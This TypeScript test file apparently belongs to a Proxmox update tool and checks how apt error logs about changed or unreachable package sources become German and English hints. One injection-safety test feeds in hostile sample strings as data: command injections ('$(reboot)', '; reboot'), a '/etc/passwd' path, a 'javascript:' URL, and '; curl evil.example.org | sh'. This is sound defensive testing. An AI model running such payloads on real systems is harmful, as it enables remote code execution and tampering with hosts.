import { describe, expect, it, vi } from 'vitest';
import { showProblem } from '../../src/lib/i18n/kept.ts';
import { withLanguage } from '../../src/lib/server/language.ts';
import { createDemoHelper } from '../../src/lib/server/helper/demo.ts';
import { readSourceTrouble, sourceProblem } from '../../src/lib/server/helper/package-sources.ts';
import { HelperError } from '../../src/lib/server/helper/source.ts';
import { createDemoSource } from '../../src/lib/server/proxmox/demo.ts';
import { openDatabase } from '../../src/lib/server/db/index.ts';
import { createDemoReleases } from '../../src/lib/server/services/releases.ts';
import { createUpdates } from '../../src/lib/server/services/updates.ts';

const log = (...lines: string[]) => ['== Prüfen', '== Ohne Sicherung', '== OS-Update von backupsystem', ...lines, 'Reading package lists...', '== Kein Funktionscheck, weil keine Adresse eingetragen ist', ''].join('\n');
const changed = (field: string, host = 'nexus.ikus-soft.com') => `E: Repository 'https://${host}/repository/apt trixie InRelease' changed its '${field}' value from '' to 'apt-release-trixie'`;
const explain = (...lines: string[]) => {
	const problem = sourceProblem(readSourceTrouble(log(...lines)), 'Original');
	return problem && showProblem(problem);
};

describe('Paketquelle braucht Zustimmung', () => {
	it('nennt die Quelle und den Befehl', () => {
		const problem = explain(changed('Label'))!;
		expect(problem.title).toBe('Eine Paketquelle braucht deine Zustimmung');
		expect(problem.hint).toContain('nexus.ikus-soft.com');
		expect(problem.hint).toMatch(/gib in der Konsole des Containers ein: apt update --allow-releaseinfo-change-label$/);
		expect(problem.detail).toBe("apt: changed its 'Label' value");
		expect(withLanguage('en', () => explain(changed('Label'))!.hint)).toMatch(/nexus\.ikus-soft\.com.*: apt update --allow-releaseinfo-change-label$/);
	});
	it.each([['Origin', 'origin'], ['Suite', 'suite'], ['Codename', 'codename'], ['Version', 'version']])('kennt das Feld %s', (field, flag) => {
		expect(explain(changed(field))!.hint).toMatch(new RegExp(`apt update --allow-releaseinfo-change-${flag}$`));
	});
	it('fasst mehrere Felder und Quellen zusammen, jedes nur einmal', () => {
		const { hint } = explain(changed('Suite'), changed('Label'), changed('Label'), changed('Label', 'b.example.org'), 'E: Failed to fetch https://c.example.org/dists/x/InRelease  Could not connect')!;
		expect(hint).toMatch(/apt update --allow-releaseinfo-change-label --allow-releaseinfo-change-suite$/);
		expect(hint).toContain('nexus.ikus-soft.com, b.example.org.');
		expect(hint).toContain('Außerdem nicht abrufbar: c.example.org.');
	});
	it('übernimmt aus dem Protokoll nichts als den Namen des Hosts', () => {
		const evil = [
			changed('Label; reboot'), changed('Label', 'user:geheim@a.example.org'), changed('Label', '$(reboot).example.org'), changed('Label', '<b>x</b>'),
			"E: Repository 'file:///etc/passwd x InRelease' changed its 'Label' value from '' to 'x'",
			"E: Repository 'javascript:alert(1) x InRelease' changed its 'Label' value from '' to '; curl evil.example.org | sh'"
		];
		expect(readSourceTrouble(log(...evil))).toEqual({ changed: ['Label'], consent: ['a.example.org'], missing: [] });
		// Without a usable name the command still helps.
		const { hint } = explain(evil[4]!)!;
		expect(hint).toMatch(/^Eine Quelle hat ihre Angaben geändert\. .*apt update --allow-releaseinfo-change-label$/);
		expect(hint).not.toContain('passwd');
		expect(readSourceTrouble(log(...Array.from({ length: 50 }, (_, i) => changed('Label', `h${i}.example.org`)))).consent).toHaveLength(5);
	});
	it('liest nur den Teil des Updates', () => {
		const text = `${changed('Label')}\n== OS-Update von x\nReading package lists...\n== Neustart, damit alle Programme die neuen Pakete nutzen\n${changed('Label')}\n`;
		expect(readSourceTrouble(text).changed).toEqual([]);
		expect(readSourceTrouble(changed('Label')).changed).toEqual([]);
	});
});

describe('Paketquelle fehlt', () => {
	it.each([
		'E: Failed to fetch http://apt.example.org/debian/dists/trixie/InRelease  Temporary failure resolving',
		"E: The repository 'http://apt.example.org/debian trixie Release' no longer has a Release file.",
		'W: An error occurred during the signature verification. GPG error: http://apt.example.org/debian trixie InRelease: NO_PUBKEY 0',
		'Error: Failed to fetch http://apt.example.org/x  404  Not Found'
	])('nennt sie: %s', (line) => {
		expect(explain(line)).toMatchObject({ title: 'Eine Paketquelle war nicht abrufbar', hint: expect.stringContaining('Betroffen: apt.example.org.'), detail: 'Original' });
	});
	it('bleibt beim allgemeinen Text, wenn das Protokoll nichts sagt', () => {
		expect(explain('E: Some index files failed to download.')).toBeNull();
	});
});

describe('Aus dem Protokoll des Agents', () => {
	const setUp = () => {
		const host = createDemoSource(() => 'healthy', 500);
		const helper = createDemoHelper(host, () => 'healthy', 500);
		const updates = createUpdates({ helper, releases: createDemoReleases({}), db: openDatabase(':memory:'), ownVmid: 100, jobsTtl: 0 });
		return { helper, updates };
	};
	const run = async ({ helper, updates }: ReturnType<typeof setUp>) => {
		await helper.start('pve-3', { type: 'update', kind: 'os', vmid: 303, backup: 'none', poolLimit: 95 });
		return vi.waitFor(async () => {
			const [job] = await updates.fetchJobs('pve-3');
			expect(job!.state).not.toBe('running');
			return job!;
		});
	};
	it('gilt als erledigt, mit Hinweis, und liest jedes Protokoll nur einmal', async () => {
		const parts = setUp();
		const spy = vi.spyOn(parts.helper, 'log');
		const job = await run(parts);
		expect(job).toMatchObject({ state: 'done', error: 'sources_failed' });
		expect(showProblem(job.problem!)).toMatchObject({ title: 'Eine Paketquelle braucht deine Zustimmung', hint: expect.stringContaining('pakete.example.org') });
		await parts.updates.fetchJobs('pve-3');
		expect(spy).toHaveBeenCalledTimes(1);
	});
	it('zeigt den allgemeinen Text, wenn das Protokoll fehlt, und fragt nicht endlos', async () => {
		const parts = setUp();
		const spy = vi.spyOn(parts.helper, 'log').mockRejectedValue(new HelperError('refused', '404', 'unknown_job'));
		const job = await run(parts);
		expect(showProblem(job.problem!).title).toBe('Nicht alle Paketquellen haben geantwortet');
		await parts.updates.fetchJobs('pve-3');
		expect(spy).toHaveBeenCalledTimes(1);
	});
	it('hört bei einem Protokoll auf, das nie endet', async () => {
		const parts = setUp();
		const spy = vi.spyOn(parts.helper, 'log').mockImplementation((_node, _id, from) => Promise.resolve({ text: 'x\n', next: from + 2, running: true }));
		await run(parts);
		expect(spy).toHaveBeenCalledTimes(4);
	});
});
